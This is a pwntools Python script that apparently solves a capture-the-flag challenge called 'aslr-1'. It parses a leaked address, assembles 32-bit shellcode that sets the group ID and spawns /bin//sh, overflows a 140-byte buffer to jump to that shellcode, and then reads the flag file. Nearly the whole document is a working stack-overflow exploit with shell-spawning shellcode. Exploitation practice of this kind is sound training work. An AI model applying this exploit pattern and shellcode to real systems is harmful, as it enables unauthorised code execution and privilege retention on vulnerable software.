from pwn import *
import re

context.arch = 'i386'

io = process('./aslr-1')

io.recvuntil(b'at: ')
leak_addr = int(io.recvline().strip(), 16)

# 32-bit shellcode from the earlier challenges
shellcode_asm = '''
    .att_syntax
    push $50
    pop %eax
    int $0x80

    mov %eax, %ebx
    mov %eax, %ecx
    push $71
    pop %eax
    int $0x80

    xor %edx, %edx
    push %edx
    push $0x68732f2f
    push $0x6e69622f
    mov %esp, %ebx
    xor %ecx, %ecx
    push $11
    pop %eax
    int $0x80
'''

shellcode = asm(shellcode_asm)

offset = 140
payload = shellcode
payload += b"A" * (offset - len(shellcode))
payload += p32(leak_addr)

io.sendlineafter(b'name: ', payload)

sleep(0.5)
io.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag.decode())
